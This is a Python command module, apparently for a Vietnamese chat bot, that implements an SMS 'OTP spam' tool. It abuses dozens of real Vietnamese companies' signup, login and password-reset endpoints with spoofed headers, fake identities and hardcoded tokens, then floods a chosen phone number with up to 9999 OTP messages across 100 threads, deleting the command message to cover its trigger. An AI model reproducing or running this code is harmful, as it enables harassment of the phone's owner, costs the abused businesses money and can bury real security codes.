def send_otp_via_30shine(sdt):
    try:
        headers = {
            'accept': 'application/json',
            'content-type': 'application/json',
            'origin': 'https://30shine.com',
            'referer': 'https://30shine.com/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'phone': sdt}
        r = requests.post('https://ls6trhs5kh.execute-api.ap-southeast-1.amazonaws.com/Prod/otp/send', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_cathaylife(sdt):
    try:
        headers = {
            'Accept': 'application/json, text/javascript, */*; q=0.01',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'Origin': 'https://www.cathaylife.com.vn',
            'Referer': 'https://www.cathaylife.com.vn/CPWeb/html/CP/Z1/CPZ1_0100/CPZ10110.html',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'X-Requested-With': 'XMLHttpRequest'
        }
        data = {'memberMap': f'{{"userName":"{generate_random_email()}","password":"BEAUTYBOX12a@","birthday":"{generate_random_birthday()}","certificateNumber":"{generate_random_id()[:12]}","phone":"{sdt}","email":"{generate_random_email()}","LINK_FROM":"signUp2","memberID":"","CUSTOMER_NAME":"{generate_random_name()}"}}', 'OTP_TYPE': 'P', 'LANGS': 'vi_VN'}
        r = requests.post('https://www.cathaylife.com.vn/CPWeb/servlet/HttpDispatcher/CPZ1_0110/reSendOTP', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_dominos(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'dmn': 'DSNKFN',
            'origin': 'https://dominos.vn',
            'referer': 'https://dominos.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'secret': 'bPG0upAJLk0gz/2W1baS2Q=='
        }
        json_data = {'phone_number': sdt, 'email': generate_random_email(), 'type': 0, 'is_register': True}
        r = requests.post('https://dominos.vn/api/v1/users/send-otp', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_vinamilk(sdt):
    try:
        headers = {
            'accept': '*/*',
            'authorization': 'Bearer null',
            'content-type': 'text/plain;charset=UTF-8',
            'origin': 'https://new.vinamilk.com.vn',
            'referer': 'https://new.vinamilk.com.vn/account/register',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        data = f'{{"type":"register","phone":"{sdt}"}}'
        r = requests.post('https://new.vinamilk.com.vn/api/account/getotp', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_batdongsan(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'referer': 'https://batdongsan.com.vn/sellernet/internal-sign-up',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        params = {'phoneNumber': sdt}
        r = requests.get('https://batdongsan.com.vn/user-management-service/api/v1/Otp/SendToRegister', params=params, headers=headers, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_gumac(sdt):
    try:
        headers = {
            'Accept': 'application/json',
            'Content-Type': 'application/json',
            'Origin': 'https://gumac.vn',
            'Referer': 'https://gumac.vn/',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'phone': sdt}
        r = requests.post('https://cms.gumac.vn/api/v1/customers/verify-phone-number', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_mutosi_register(sdt):
    try:
        headers = {
            'Accept': 'application/json, text/plain, */*',
            'Authorization': 'Bearer 226b116857c2788c685c66bf601222b56bdc3751b4f44b944361e84b2b1f002b',
            'Content-Type': 'application/json',
            'Origin': 'https://mutosi.com',
            'Referer': 'https://mutosi.com/',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'name': generate_random_name(), 'phone': sdt, 'password': 'Vjyy1234@', 'confirm_password': 'Vjyy1234@', 'firstname': None, 'lastname': None, 'verify_otp': 0, 'store_token': '226b116857c2788c685c66bf601222b56bdc3751b4f44b944361e84b2b1f002b', 'email': generate_random_email(), 'birthday': '2006-02-13', 'accept_the_terms': 1, 'receive_promotion': 1}
        r = requests.post('https://api-omni.mutosi.com/client/auth/register', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_mutosi_reset(sdt):
    try:
        headers = {
            'Accept': 'application/json, text/plain, */*',
            'Authorization': 'Bearer 226b116857c2788c685c66bf601222b56bdc3751b4f44b944361e84b2b1f002b',
            'Content-Type': 'application/json',
            'Origin': 'https://mutosi.com',
            'Referer': 'https://mutosi.com/',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'phone': sdt, 'token': generate_random_id(), 'source': 'web_consumers'}
        r = requests.post('https://api-omni.mutosi.com/client/auth/reset-password/send-phone', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_vietair(sdt):
    try:
        headers = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://vietair.com.vn',
            'referer': f'https://vietair.com.vn/khach-hang-than-quen/xac-nhan-otp-dang-ky?sq_id=30149&mobile={sdt}',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        data = {'op': 'PACKAGE_HTTP_POST', 'path_ajax_post': '/service03/sms/get', 'package_name': 'PK_FD_SMS_OTP', 'object_name': 'INS', 'P_MOBILE': sdt, 'P_TYPE_ACTIVE_CODE': 'DANG_KY_NHAN_OTP'}
        r = requests.post('https://vietair.com.vn/Handler/CoreHandler.ashx', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_fahasa(sdt):
    try:
        headers = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://www.fahasa.com',
            'referer': 'https://www.fahasa.com/customer/account/login/referer/aHR0cHM6Ly93d3cuZmFoYXNhLmNvbS9jdXN0b21lci9hY2NvdW50L2luZGV4Lw,,/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        data = {'phone': sdt}
        r = requests.post('https://www.fahasa.com/ajaxlogin/ajax/checkPhone', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_shopiness(sdt):
    try:
        headers = {
            'Accept': '*/*',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'Origin': 'https://shopiness.vn',
            'Referer': 'https://shopiness.vn/',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'X-Requested-With': 'XMLHttpRequest'
        }
        data = {'action': 'verify-registration-info', 'phoneNumber': sdt, 'refCode': ''}
        r = requests.post('https://shopiness.vn/ajax/user', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_mocha35(sdt):
    try:
        headers = {
            'User-Agent': 'mocha/1.28 (iPhone; iOS 17.0.2; Scale/3.00)',
            'Content-Type': 'application/x-www-form-urlencoded',
            'APPNAME': 'MC35',
            'countryCode': 'VN',
            'languageCode': 'vi',
            'Accept-Language': 'vi-VN;q=1'
        }
        data = f'clientType=ios&countryCode=VN&device=iPhone15%2C3&os_version=iOS_17.0.2&platform=ios&revision=11224&username={sdt}&version=1.28'
        r = requests.post('https://v2sslapimocha35.mocha.com.vn/ReengBackendBiz/genotp/v32', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_bibabo(sdt):
    try:
        headers = {
            'User-Agent': 'bibabo/522 CFNetwork/1474 Darwin/23.0.0',
            'Accept': 'application/json, text/plain, */*',
            'accept-language': 'vi-VN,vi;q=0.9'
        }
        params = {'phone': sdt, 'reCaptchaToken': 'undefined', 'appId': '7', 'version': '2'}
        r = requests.get('https://one.bibabo.vn/api/v1/login/otp/createOtp', params=params, headers=headers, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_moca(sdt):
    try:
        headers = {
            'User-Agent': 'Pass/2.10.156 (iPhone; iOS 17.0.2; Scale/3.00)',
            'x-moca-api-version': '2',
            'platform': 'P_IOS-2.10.156',
            'accept-language': 'vi'
        }
        params = {'phoneNumber': sdt}
        r = requests.get('https://moca.vn/moca/v2/users/role', params=params, headers=headers, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_pantio(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://pantio.vn',
            'referer': 'https://pantio.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        params = {'domain': 'pantiofashion.myharavan.com'}
        data = {'phoneNumber': sdt}
        r = requests.post('https://api.suplo.vn/v1/auth/customer/otp/sms/generate', params=params, headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_routine(sdt):
    try:
        headers = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://routine.vn',
            'referer': 'https://routine.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        data = {'telephone': sdt, 'isForgotPassword': '0'}
        r = requests.post('https://routine.vn/customer/otp/send/', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_tima(sdt):
    try:
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://tima.vn',
            'referer': 'https://tima.vn/vay-tien-online/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        data = {'application_full_name': generate_random_name(), 'application_mobile_phone': sdt, 'CityId': '1', 'DistrictId': '16', 'rules': 'true', 'TypeTime': '1', 'application_amount': '0', 'application_term': '0', 'IsApply': '1', 'product_id': '2'}
        r = requests.post('https://tima.vn/Borrower/RegisterLoanCreditFast', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_paynet(sdt):
    try:
        headers = {
            'Accept': 'application/json, text/javascript, */*; q=0.01',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'Origin': 'https://merchant.paynetone.vn',
            'Referer': 'https://merchant.paynetone.vn/User/Create',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'X-Requested-With': 'XMLHttpRequest'
        }
        data = {'MobileNumber': sdt, 'IsForget': 'N'}
        r = requests.post('https://merchant.paynetone.vn/User/GetOTP', headers=headers, data=data, timeout=3, verify=False)
        return r.status_code == 200
    except:
        return False
def send_otp_via_moneygo(sdt):
    try:
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://moneygo.vn',
            'referer': 'https://moneygo.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        data = {'_token': generate_random_id(), 'total': '56688000', 'phone': sdt, 'agree': '1'}
        r = requests.post('https://moneygo.vn/dang-ki-vay-nhanh', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_pico(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'origin': 'https://pico.vn',
            'referer': 'https://pico.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'region-code': 'MB'
        }
        json_data = {'phone': sdt}
        r = requests.post('https://auth.pico.vn/user/api/auth/login/request-otp', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_pnj(sdt):
    try:
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://www.pnj.com.vn',
            'referer': 'https://www.pnj.com.vn/customer/login',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        data = {'_method': 'POST', '_token': generate_random_id(), 'type': 'zns', 'phone': sdt}
        r = requests.post('https://www.pnj.com.vn/customer/otp/request', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_tiniworld(sdt):
    try:
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://prod-tini-id.nkidworks.com',
            'referer': 'https://prod-tini-id.nkidworks.com/login?clientId=609168b9f8d5275ea1e262d6&requiredLogin=true&redirectUrl=https://tiniworld.com',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        data = {'_csrf': '', 'clientId': '609168b9f8d5275ea1e262d6', 'redirectUrl': 'https://tiniworld.com', 'phone': sdt}
        r = requests.post('https://prod-tini-id.nkidworks.com/auth/tinizen', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_takomo(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json;charset=UTF-8',
            'origin': 'https://lk.takomo.vn',
            'referer': f'https://lk.takomo.vn/?phone={sdt}&amount=2000000&term=7&utm_source=pop_up&utm_medium=organic&utm_campaign=direct_takomo&utm_content=mainpage_popup_login',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'data': {'phone': sdt, 'code': 'resend', 'channel': 'ivr'}}
        r = requests.post('https://lk.takomo.vn/api/4/client/otp/send', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
ALL_APIS = [
    send_otp_via_sapo, send_otp_via_viettel_login, send_otp_via_medicare, send_otp_via_tv360,
    send_otp_via_dienmayxanh, send_otp_via_kingfoodmart, send_otp_via_mocha, send_otp_via_fptplay_register,
    send_otp_via_fptplay_reset, send_otp_via_vieon, send_otp_via_ghn, send_otp_via_lottemart,
    send_otp_via_vayvnd, send_otp_via_shopee, send_otp_via_thegioididong, send_otp_via_fptshop,
    send_otp_via_winmart, send_otp_via_vietloan, send_otp_via_lozi, send_otp_via_f88,
    send_otp_via_spacet, send_otp_via_vinpearl, send_otp_via_traveloka, send_otp_via_dongplus,
    send_otp_via_longchau, send_otp_via_galaxyplay, send_otp_via_emartmall,
    send_otp_via_ahamove, send_otp_via_viettelpay, send_otp_via_xanhsm_sms, send_otp_via_xanhsm_zalo,
    send_otp_via_popeyes, send_otp_via_acheckin, send_otp_via_appota, send_otp_via_watsons,
    send_otp_via_hoangphuc, send_otp_via_fmcomvn, send_otp_via_reebok, send_otp_via_thefaceshop,
    send_otp_via_beautybox, send_otp_via_futabus, send_otp_via_viettelpost, send_otp_via_myviettel2,
    send_otp_via_myviettel3, send_otp_via_tokyolife, send_otp_via_30shine, send_otp_via_cathaylife,
    send_otp_via_dominos, send_otp_via_vinamilk, send_otp_via_batdongsan, send_otp_via_gumac,
    send_otp_via_mutosi_register, send_otp_via_mutosi_reset, send_otp_via_vietair, send_otp_via_fahasa,
    send_otp_via_shopiness, send_otp_via_mocha35, send_otp_via_bibabo, send_otp_via_moca,
    send_otp_via_pantio, send_otp_via_routine, send_otp_via_tima, send_otp_via_moneygo,
    send_otp_via_takomo, send_otp_via_paynet, send_otp_via_pico, send_otp_via_pnj, send_otp_via_tiniworld
]
PRIORITY_APIS = [
    send_otp_via_tv360,
    send_otp_via_mocha,
    send_otp_via_longchau,
    send_otp_via_viettelpost,
    send_otp_via_fptshop,
    send_otp_via_batdongsan,
    send_otp_via_30shine,
    send_otp_via_vinamilk,
    send_otp_via_fahasa,
    send_otp_via_sapo,
    send_otp_via_dominos,
    send_otp_via_ahamove,
    send_otp_via_viettel_login,
    send_otp_via_medicare,
    send_otp_via_dienmayxanh,
    send_otp_via_thegioididong,
    send_otp_via_winmart,
    send_otp_via_lottemart,
    send_otp_via_shopee,
    send_otp_via_ghn,
    send_otp_via_galaxyplay,
    send_otp_via_emartmall,
    send_otp_via_vayvnd,
    send_otp_via_spacet,
    send_otp_via_vietair,
    send_otp_via_routine,
    send_otp_via_pico,
]
def get_active_apis_with_priority(api_list):
    priority_active = []
    normal_active = []
    for api in api_list:
        if api.__name__ in DEAD_APIS:
            continue
        if api in PRIORITY_APIS:
            priority_active.append(api)
        else:
            normal_active.append(api)
    if priority_active:
        return priority_active
    if normal_active:
        return normal_active
    DEAD_APIS.clear()
    return [api for api in api_list if api in PRIORITY_APIS] or api_list
def spamotpCommand(self, message, data, userId, threadId, type):
    raw = (getattr(message, "text", "") or "").strip()
    parts = raw.split()
    args = parts[1:]
    if len(args) < 2:
        self.replyMessageStyle(
            f"SPAM OTP SMS\n"
            f"Cú pháp: {getattr(self, 'prefix', '.')}spamotp <sđt> <số_lần>\n"
            f"Tổng API: {len(ALL_APIS)}",
            data, threadId, type, color="yl", title="WARNING", userId=userId
        )
        return
    phone_raw = args[0]
    try:
        count = int(args[1])
        if count > 9999:
            count = 9999
            self.sendWarning("Giới hạn 9999 lần", threadId, type, data)
        if count < 1:
            count = 1
    except ValueError:
        self.sendError("Số lần phải là số nguyên.", threadId, type, data)
        return
    phone = normalize_phone(phone_raw)
    if not re.fullmatch(r'\d{9,10}', phone):
        self.sendError(f"Số không hợp lệ: {phone_raw}", threadId, type, data)
        return
    try:
        self.revokeMessage(data, userId, threadId, type)
    except:
        pass
    phone_hidden = hide_phone(phone)
    network = get_network(phone)
    now = datetime.now().strftime("%H:%M:%S %d/%m/%Y")
    active_apis = get_active_apis_with_priority(ALL_APIS)
    start_msg = (
        f"🚀 **SPAM OTP** 🚀\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📱 Số: {phone_hidden}\n"
        f"📶 Nhà mạng: {network}\n"
        f"📊 Số lần: {count}\n"
        f"🌐 API: {len(active_apis)}/{len(ALL_APIS)}\n"
        f"⏰ Bắt đầu: {now}"
    )
    self.replyMessageStyle(start_msg, data, threadId, type, color="yl", title="WARNING", userId=userId)
    success_count = 0
    fail_count = 0
    max_workers = min(100, count)
    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
        futures = []
        for i in range(count):
            active = get_active_apis_with_priority(ALL_APIS)
            if not active:
                DEAD_APIS.clear()
                active = PRIORITY_APIS or ALL_APIS
            func = random.choice(active)
            futures.append(executor.submit(send_otp_smart, phone, func))
            if i % 100 == 0:
                time.sleep(0.02)
        completed = 0
        for future in concurrent.futures.as_completed(futures):
            if future.result():
                success_count += 1
            else:
                fail_count += 1
            completed += 1
            if completed % 100 == 0 or completed == count:
                progress = f"🔄 {completed}/{count} | ✅ {success_count} | ❌ {fail_count}"
                self.sendMessageStyle(progress, threadId, type, color="yl", title="WARNING", userId=userId)
    end_time = datetime.now().strftime("%H:%M:%S %d/%m/%Y")
    report = (
        f"✅ **SPAM OTP HOÀN TẤT!** ✅\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📱 Số: {phone_hidden}\n"
        f"📶 Nhà mạng: {network}\n"
        f"📊 Tổng: {count}\n"
        f"✅ Thành công: {success_count}\n"
        f"❌ Thất bại: {fail_count}\n"
        f"⏰ Kết thúc: {end_time}"
    )
    self.replyMessageStyle(report, data, threadId, type, color="gr", title="SUCCESS", userId=userId)
dependencies = {
    "name":        "spamotp",
    "permission":  4,
    "cooldown":    0,
    "description": "Spam SMS OTP bằng hơn 70 API khác nhau (ưu tiên API hoạt động)",
    "alias":       ["otp", "flood", "spa"],
    "main":        spamotpCommand,
}